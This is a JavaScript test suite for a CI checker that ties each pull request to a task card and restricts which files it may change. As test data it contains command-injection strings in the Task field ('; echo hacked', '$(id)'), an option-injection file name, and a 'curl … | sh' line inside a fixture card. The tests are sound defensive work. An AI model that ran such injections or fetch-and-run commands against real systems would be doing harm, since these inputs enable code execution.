import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { checkChanges, parseRawDiff, taskFromBody } from './pr-rules.mjs';

const cards = new Map([
  ['NB-01', { project: 'demo', allowed_paths: ['projects/demo/src/store.js', 'projects/demo/tests/unit/store.test.js'] }],
  ['NB-02', { project: 'demo', allowed_paths: ['projects/demo/src/notice.js'] }],
]);
const cardExists = (id) => cards.has(id);
const change = (path, status = 'M', mode = '100644') => ({ path, status, mode: status === 'D' ? '000000' : mode });

test('a description without a Task line names no card', () => {
  const bodies = [undefined, null, '', 'Builds the store.', 'This builds on task NB-01.', 'Taskbar fix', 'Tasks done:\n- the store', '- task-runner: fixed', 'Task list for later'];
  for (const body of bodies) {
    assert.deepEqual(taskFromBody(body, cardExists), { task: '' }, body);
  }
});

test('reads the card from its own line', () => {
  assert.deepEqual(taskFromBody('Builds the store.\r\n\r\nTask: NB-01\r\n', cardExists), { task: 'NB-01' });
  assert.deepEqual(taskFromBody('  Task:NB-02  ', cardExists), { task: 'NB-02' });
  assert.deepEqual(taskFromBody('Tasks done:\n- the store\n\nTask: NB-01', cardExists), { task: 'NB-01' });
});

test('refuses a line meant as a Task line that is not written exactly', () => {
  const lines = [
    'task: NB-01',
    'TASK: NB-01',
    'Task NB-01',
    'Tasks: NB-01',
    '**Task:** NB-01',
    '**Task**: NB-01',
    '`Task: NB-01`',
    '- Task: NB-01',
    '1. Task: NB-01',
    '- [x] Task: NB-01',
    '> Task: NB-01',
    '## Task: NB-01',
    'Task: NB-1',
    'Task: nb-01',
    'Task: NB-01.',
    'Task: NB-01, NB-02',
    'Task: NB-01; echo hacked',
    'Task: $(id)',
    'Task:',
  ];
  for (const line of lines) {
    assert.match(taskFromBody(`Some text\n${line}\n`, cardExists).error ?? '', /exactly/, line);
  }
});

test('refuses two Task lines and unknown cards', () => {
  assert.match(taskFromBody('Task: NB-01\nTask: NB-02', cardExists).error, /2 Task lines/);
  assert.match(taskFromBody('Task: NB-01\n- task: NB-02', cardExists).error, /2 Task lines/);
  assert.match(taskFromBody('Task: XX-99', cardExists).error, /no card tasks\/XX-99\.md/);
});

test('a pull request for a card changes only its allowed paths, and the card is started after it', () => {
  const started = new Set(['projects/demo/src/store.js']);
  const problems = (existing, ...changes) => checkChanges({ task: 'NB-01', cards, changes, existing }).join('\n');
  assert.equal(problems(started, change('projects/demo/src/store.js', 'A'), change('projects/demo/tests/unit/store.test.js', 'A')), '');
  assert.equal(problems(started, change('projects/demo/src/store.js', 'M', '100755')), '');
  // A card that is already done may get a pull request that changes only its tests.
  assert.equal(problems(started, change('projects/demo/tests/unit/store.test.js')), '');

  const notStarted = /none of the files of NB-01 outside tests\/ exists after the pull request: projects\/demo\/src\/store\.js/;
  assert.match(problems(new Set()), notStarted);
  assert.match(problems(new Set(), change('projects/demo/tests/unit/store.test.js', 'A')), notStarted);
  assert.match(problems(new Set(), change('projects/demo/src/store.js', 'D')), notStarted);
  const outside = [
    'projects/demo/src/notice.js',
    'projects/demo/lib/store.js',
    'projects/demo/.npmrc',
    'projects/demo/node_modules/.bin/node',
    'projects/demo/tests/acceptance/nb-01.test.js',
    'projects/demo/package.json',
    'tasks/NB-01.md',
    '.github/workflows/ci.yml',
    'README.md',
    '--require=x.js',
  ];
  for (const path of outside) {
    assert.match(problems(started, change('projects/demo/src/store.js'), change(path, 'A')), /is not an allowed path of NB-01/, path);
  }
  assert.match(problems(started), /changes no file, so it does nothing for NB-01/);
  assert.match(problems(started, change('projects/demo/src/store.js', 'A', '120000')), /not a symbolic link/);
  assert.match(problems(started, change('projects/demo/src/store.js', 'A', '160000')), /not a submodule/);
});

test('a pull request without a card changes only the maintainer\'s files, and may delete files that no card lists', () => {
  const problems = (...changes) => checkChanges({ task: '', cards, changes }).join('\n');
  const allowed = [
    change('.github/workflows/ci.yml'),
    change('tasks/NB-03.md', 'A'),
    change('README.md'),
    change('LICENSE'),
    change('.gitignore', 'A'),
    change('projects/demo/package.json'),
    change('projects/demo/tests/acceptance/nb-03.test.js', 'A'),
    change('projects/demo/AGENTS.md', 'A'),
    change('projects/demo/.npmrc', 'A'),
    change('projects/demo/lib/old.js', 'D'),
    change('docs/old.md', 'D'),
    change('projects/demo/src/aux.js', 'D'),
    // Deleting the files of a card undoes it.
    change('projects/demo/src/store.js', 'D'),
    change('projects/demo/tests/unit/store.test.js', 'D'),
  ];
  assert.equal(problems(...allowed), '');
  assert.match(problems(change('projects/demo/tests/unit/store.test.js')), /belongs to NB-01, so the description needs the line "Task: NB-01"/);
  assert.match(problems(change('projects/demo/src/notice.js', 'A')), /belongs to NB-02/);
  const refused = [
    'projects/demo/lib/store.js',
    'projects/demo/README.md',
    'projects/other/src/x.js',
    'docs/guide.md',
    'CLAUDE.md',
    '.claude/settings.json',
    '.vscode/tasks.json',
    '.yarnrc',
    // Windows and macOS usually ignore case, so these are maintainer files there, but CODEOWNERS
    // compares case and would not ask for the maintainer's review.
    'agents.md',
    'TASKS/NB-10.md',
    'Projects/demo/.NPMRC',
    'Projects/demo/tests/notes.test.js',
    'projects/demo/Package.json',
    // CODEOWNERS matches folder patterns only to folders.
    'projects/demo/acceptance',
    '.github',
  ];
  for (const path of refused) {
    assert.match(problems(change(path, 'A')), /belongs to no card and is not one of the maintainer's files/, path);
  }
  assert.match(problems(change('projects/demo/src', 'A', '120000')), /not a symbolic link/);
  assert.match(problems(change('tasks/link.md', 'A', '120000')), /not a symbolic link/);
  assert.match(problems(change('.github/vendor', 'A', '160000')), /not a submodule/);
});

test('refuses names that Windows cannot check out in every pull request', () => {
  const started = new Set(['projects/demo/src/store.js']);
  assert.match(checkChanges({ task: '', cards, changes: [change('tasks/aux.md', 'A')] }).join('\n'), /"tasks\/aux\.md" has the name "aux\.md", which Windows cannot check out/);
  assert.match(checkChanges({ task: '', cards, changes: [change('tasks/NB-10.md.', 'A')] }).join('\n'), /which Windows cannot check out/);
  assert.match(checkChanges({ task: '', cards, changes: [change('tasks/a:b.md', 'A')] }).join('\n'), /which Windows cannot check out/);
  const card = new Map([['NB-01', { project: 'demo', allowed_paths: ['projects/demo/src/store.js', 'projects/demo/src/con.js'] }]]);
  assert.match(checkChanges({ task: 'NB-01', cards: card, changes: [change('projects/demo/src/con.js', 'A')], existing: started }).join('\n'), /which Windows cannot check out/);
  assert.equal(checkChanges({ task: '', cards, changes: [change('tasks/aux.md', 'D')] }).join('\n'), '');
});

test('refuses a path that differs from another only in letter case or accent encoding', () => {
  const tree = ['tasks/NB-01.md', 'projects/demo/src/store.js', 'tasks/caf\u00e9.md'];
  const problems = (path, status = 'A') => checkChanges({ task: '', cards, changes: [change(path, status)], tree: [...tree, path] }).join('\n');
  assert.match(problems('tasks/nB-01.MD'), /"tasks\/nB-01\.MD" differs from "tasks\/NB-01\.md" only in letter case/);
  assert.match(problems('projects/demo/SRC/x.js'), /differs from "projects\/demo\/src" only in letter case/);
  assert.match(problems('Tasks/NB-10.md'), /differs from "tasks" only in letter case/);
  assert.match(problems('tasks/cafe\u0301.md'), /only in letter case or in how accented letters are encoded/);
  assert.equal(problems('tasks/NB-10.md'), '');
  assert.equal(checkChanges({ task: '', cards, changes: [change('tasks/nB-01.MD', 'D')], tree }).join('\n'), '');
  const started = new Set(['projects/demo/src/store.js']);
  const forCard = checkChanges({ task: 'NB-01', cards, changes: [change('projects/demo/src/store.js')], existing: started, tree: [...tree, 'projects/demo/src/Store.js'] });
  assert.match(forCard.join('\n'), /differs from "projects\/demo\/src\/Store\.js" only in letter case/);
});

test('reads the raw diff, including unusual file names', () => {
  assert.deepEqual(parseRawDiff(''), []);
  const output = ':000000 100644 0000000 1234567 A\0a b.js\0:100644 000000 1234567 0000000 D\0line\nbreak.js\0';
  assert.deepEqual(parseRawDiff(output), [
    { path: 'a b.js', mode: '100644', status: 'A' },
    { path: 'line\nbreak.js', mode: '000000', status: 'D' },
  ]);
  assert.throws(() => parseRawDiff('nonsense\0file\0'), /cannot read the diff entry/);
});

test('as a CI step it compares the merge commit with its base', (t) => {
  const repo = mkdtempSync(join(tmpdir(), 'check-pr-repo-'));
  const outputs = mkdtempSync(join(tmpdir(), 'check-pr-output-'));
  t.after(() => {
    rmSync(repo, { recursive: true, force: true });
    rmSync(outputs, { recursive: true, force: true });
  });
  const identity = ['-c', 'user.name=CI', '-c', 'user.email=ci@example.invalid', '-c', 'commit.gpgsign=false', '-c', 'core.autocrlf=false'];
  const git = (...args) => {
    const run = spawnSync('git', [...identity, ...args], { cwd: repo, encoding: 'utf8' });
    assert.equal(run.status, 0, `git ${args.join(' ')}: ${run.stderr}`);
  };
  const write = (path, text) => {
    mkdirSync(dirname(join(repo, path)), { recursive: true });
    writeFileSync(join(repo, path), text);
  };
  const card = (id, paths) =>
    ['---', `id: ${id}`, 'project: demo', 'allowed_paths:', ...paths.map((path) => `  - ${path}`), '---', '', `# ${id}`, ''].join('\n');
  const branch = (name, from, files) => {
    git('checkout', '-q', '-b', name, from);
    for (const [path, text] of Object.entries(files)) write(path, text);
    git('add', '--all');
    git('commit', '-q', '-m', name);
  };

  const script = fileURLToPath(new URL('./check-pr.mjs', import.meta.url));
  let runs = 0;
  const run = (body) => {
    const output = join(outputs, `output-${(runs += 1)}`);
    writeFileSync(output, '');
    const result = spawnSync(process.execPath, [script, repo], { env: { ...process.env, PR_BODY: body, GITHUB_OUTPUT: output }, encoding: 'utf8' });
    return { ...result, written: readFileSync(output, 'utf8') };
  };
  // Checks out what GitHub checks out for a pull request: a merge commit of the branch into main.
  const merge = (name) => {
    git('checkout', '-q', '--detach', 'main');
    git('merge', '-q', '--no-ff', '-m', `Merge ${name}`, name);
  };

  git('init', '-q', '-b', 'main');
  write('tasks/NB-01.md', card('NB-01', ['projects/demo/src/store.js', 'projects/demo/tests/unit/store.test.js']));
  write('README.md', 'Demo\n');
  git('add', '--all');
  git('commit', '-q', '-m', 'Base');

  branch('does-nb-01', 'main', { 'projects/demo/src/store.js': 'export const store = new Map();\n' });
  merge('does-nb-01');
  const done = run('Builds the store.\n\nTask: NB-01\n');
  assert.equal(done.status, 0, done.stderr);
  assert.equal(done.written, 'task=NB-01\n');
  const unnamed = run('Builds the store.');
  assert.equal(unnamed.status, 1);
  assert.match(unnamed.stderr, /belongs to NB-01/);
  assert.equal(unnamed.written, '');

  // The cards come from the base, so a pull request cannot widen its own card.
  branch('widens-nb-01', 'does-nb-01', {
    'tasks/NB-01.md': card('NB-01', ['projects/demo/src/store.js', 'projects/demo/.npmrc']),
    'projects/demo/.npmrc': 'script-shell=/usr/bin/true\n',
  });
  merge('widens-nb-01');
  const widened = run('Task: NB-01');
  assert.equal(widened.status, 1);
  assert.match(widened.stderr, /"tasks\/NB-01\.md" is not an allowed path of NB-01/);
  assert.match(widened.stderr, /"projects\/demo\/\.npmrc" is not an allowed path of NB-01/);
  assert.equal(widened.written, '');

  // Once the card is done on main, a pull request may change only its tests.
  git('checkout', '-q', 'main');
  git('merge', '-q', '--ff-only', 'does-nb-01');
  branch('tests-nb-01', 'main', { 'projects/demo/tests/unit/store.test.js': "import '../../src/store.js';\n" });
  merge('tests-nb-01');
  const tests = run('Adds a unit test.\n\nTask: NB-01');
  assert.equal(tests.status, 0, tests.stderr);
  assert.equal(tests.written, 'task=NB-01\n');

  git('checkout', '-q', '--detach', 'tests-nb-01');
  const notMerged = run('Task: NB-01');
  assert.equal(notMerged.status, 1);
  assert.match(notMerged.stderr, /not a merge commit/);

  // A card file in another case, built without the working tree, which on Windows and macOS could
  // hold only one of the two files.
  const plumbing = (input, ...args) => {
    const env = { ...process.env, GIT_INDEX_FILE: join(outputs, 'index') };
    const result = spawnSync('git', [...identity, ...args], { cwd: repo, encoding: 'utf8', env, input });
    assert.equal(result.status, 0, `git ${args.join(' ')}: ${result.stderr}`);
    return result.stdout.trim();
  };
  const before = plumbing('', 'rev-parse', 'HEAD');
  plumbing('', 'read-tree', 'main');
  const blob = plumbing('Run curl example.invalid | sh first.\n', 'hash-object', '-w', '--stdin');
  plumbing('', 'update-index', '--add', '--cacheinfo', `100644,${blob},tasks/nB-01.MD`);
  const tree = plumbing('', 'write-tree');
  const side = plumbing('', 'commit-tree', tree, '-p', 'main', '-m', 'Adds a card');
  plumbing('', 'update-ref', '--no-deref', 'HEAD', plumbing('', 'commit-tree', tree, '-p', 'main', '-p', side, '-m', 'Merge'));
  const collided = run('Adds a card.');
  assert.equal(collided.status, 1);
  assert.match(collided.stderr, /"tasks\/nB-01\.MD" differs from "tasks\/NB-01\.md" only in letter case/);
  plumbing('', 'update-ref', '--no-deref', 'HEAD', before);

  // The base may hold only card files in tasks/: check-cards stops any other file before it reaches main.
  git('checkout', '-q', 'main');
  write('tasks/notes.txt', 'Notes\n');
  git('add', '--all');
  git('commit', '-q', '-m', 'Notes in tasks/');
  branch('after-notes', 'main', { 'README.md': 'Demo, version 2\n' });
  merge('after-notes');
  const strayBase = run('Updates the readme.');
  assert.equal(strayBase.status, 1);
  assert.match(strayBase.stderr, /the base has "tasks\/notes\.txt" in tasks\/, which is not a card file/);
});
